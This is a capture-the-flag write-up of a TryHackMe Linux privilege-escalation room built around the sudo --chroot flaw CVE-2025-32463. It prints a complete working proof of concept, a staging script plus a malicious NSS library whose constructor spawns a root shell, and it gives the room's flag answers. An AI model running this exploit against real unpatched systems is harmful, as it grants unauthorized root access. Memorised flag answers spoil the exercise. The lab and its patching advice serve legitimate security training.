---
title: "TryHackMe Top of the Stairs: CVE-2025-32463 Sudo to Root"
date: 2026-12-21T23:01:00+05:30
lastmod: 2026-12-21T23:01:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-topstairs/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - Advent of Cyber
  - privilege escalation
  - CVE-2025-32463
  - sudo
  - Linux privesc

draft: false
description: "TryHackMe Top of the Stairs walkthrough: SSH in as a low-privilege user, then exploit CVE-2025-32463 (sudo --chroot) to load a malicious NSS library and get root."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|Top of the Stairs |![Top of the Stairs room icon](https://cdn-images.tryhackme.com/room-icons/5f04259cf9bf5b57aed2c476-1795782710838)|

Top of the Stairs is Day 21 of TryHackMe Advent of Cyber 2026, and it is a guided Linux privilege escalation box. The story has Techo gone rogue on `techo-relay`, an old grid box he quietly reclaimed root on. You start with a working login for an ordinary account and have to climb from that foothold all the way to root. The whole room is really one modern CVE, CVE-2025-32463, the sudo chroot flaw that gives you root even when you are not in the sudoers file at all.

It is rated Easy and the exploit is pre-staged on the box, so the value is in understanding why it works rather than finding it. If you like the privilege-escalation theme, it pairs well with [The Unwinnable Game](/post/thm-room-sq1-unwinnable-game/), where the root step is a file-drop runner, and [Creative](/post/thm-room-creative/), where it is an `LD_PRELOAD` sudo rule. Every command below ran from the AttackBox over the room VPN.

## Task 1 and 2: the groundwork and the foothold

The first two tasks set the vocabulary before you touch the box. The all-powerful Linux account with user ID 0 is **root**. The Baron Samedit flaw (CVE-2021-3156) abused the very command people trust to run things as an administrator, which is **sudo**. When the SUID bit is set on a program, it runs with the privileges of the file's **owner**, not the person who launched it. And moving straight up from an ordinary account to the admin account, rather than sideways into another account at the same level, is **vertical** privilege escalation.

With that in mind, connect to the box. The room hands you a login for `bandit-hunter` (the password is provided in the task and redacted here). From the AttackBox:

```bash
  # SSH into techo-relay as the low-privilege user
ssh bandit-hunter@TARGET_IP
  # password supplied by the room, entered at the hidden prompt

  # who are we, and can we sudo?
id
sudo --version | head -1
sudo -l
```

![Recon on techo-relay: uid 1001 bandit-hunter, sudo 1.9.15p5, and sudo -l refused](/img/thm-topstairs/01-recon.png)

The output is the whole story of the room:

```text
uid=1001(bandit-hunter) gid=1001(bandit-hunter) groups=1001(bandit-hunter)
Sudo version 1.9.15p5
Sorry, user bandit-hunter may not run sudo on techo-relay.
```

We are uid 1001 with no special groups, and `sudo -l` tells us flatly that this user may not run sudo at all. On an older box that would be the end of the easy wins. Here it is the opposite: the installed sudo is **1.9.15p5**, and that version number is the vulnerability.

## Task 3: finding the weakness

CVE-2025-32463 is a heap-based local privilege escalation in sudo, disclosed in mid 2025 and affecting sudo 1.9.14 through 1.9.17. The flaw lives in the chroot handling, reached through the command-line option **--chroot** (short form `-R`). When sudo is asked to chroot into a directory, it resolves the system name-service configuration from inside that user-controlled directory before it drops into the chroot. That means sudo reads an attacker-supplied `/etc/nsswitch.conf` and then loads an attacker-supplied NSS module as root.

So the exploit plants a fake root directory with its own name-service config. The malicious configuration file dropped inside that fake root is **nsswitch.conf**, pointing at a custom NSS library whose constructor runs as root. The key point, and why this room is a good teaching example, is that none of this needs a sudoers entry. The crash and the library load happen during sudo's own startup, before it ever checks whether you are allowed to run anything.

The fix landed in sudo **1.9.17p1**, which is the release you would upgrade to in order to defend `techo-relay`. Anything in the 1.9.14 to 1.9.17 window, like the 1.9.15p5 on this box, is exploitable.

{{< ad >}}

The box ships the proof of concept in the home directory as `exploit.sh` and `library.c`:

```bash
  # exploit.sh (the sudo-chwoot PoC)
STAGE=$(mktemp -d /tmp/sudowoot.XXXXXX); cd "$STAGE"
mkdir -p woot/etc libnss_
cp /etc/group woot/etc/group
echo "passwd: /woot1337" > woot/etc/nsswitch.conf
gcc -shared -fPIC -Wl,-init,woot -o libnss_/woot1337.so.2 library.c
sudo -R woot woot
```

```c
  // library.c: constructor fires during sudo startup, as root
__attribute__((constructor)) void woot(void) {
    setreuid(0,0); setregid(0,0);
    chdir("/");
    execl("/bin/bash", "/bin/bash", NULL);
}
```

The script builds a fake `woot/etc/nsswitch.conf` that tells sudo to resolve `passwd` from a library named `woot1337`, compiles `library.c` into `libnss_/woot1337.so.2`, and runs `sudo -R woot woot`. The `-R` is the vulnerable `--chroot`. Sudo loads the library from the fake root as root, the constructor executes `/bin/bash`, and the command string itself never has to be a valid sudo rule.

## Task 4: the climb

Run it, confirm root, and read the flag:

```bash
cd ~ && ./exploit.sh
  # dropped into a root shell
id
cat /root/flag.txt
```

![Root shell on techo-relay via CVE-2025-32463, uid 0 and the flag](/img/thm-topstairs/02-root.png)

```text
uid=0(root) gid=0(root) groups=0(root),1001(bandit-hunter)
techo-relay
THM{Priv_escing_to_the_grid}
```

The prompt turns to `root@techo-relay`, `id` reports uid 0, and the flag is **THM{Priv_escing_to_the_grid}**. Techo loses the grid.

## Takeaways

Two things worth keeping from this room. First, a version string is an attack surface. The box offered no SUID oddities, no writable cron, no sudoers entry to abuse, and `sudo -l` refused outright. The one fact that mattered was `sudo --version` returning 1.9.15p5, and recognizing that number as inside the CVE-2025-32463 range turned a dead end into instant root. Always fingerprint the privileged binaries before assuming there is nothing there.

Second, the reason this CVE is dangerous is that it bypasses the policy entirely. Most sudo abuse depends on a permissive rule in the sudoers file. This one fires inside sudo's own chroot setup, before the authorization check, so a user who is explicitly denied all sudo access still gets root. The only real defence is to patch: upgrade to 1.9.17p1 or later. If you cannot patch immediately, treat any host still shipping a 1.9.14 to 1.9.17 sudo as already compromised by any local user.

Room solved 100%: 4 tasks, 11 answers.
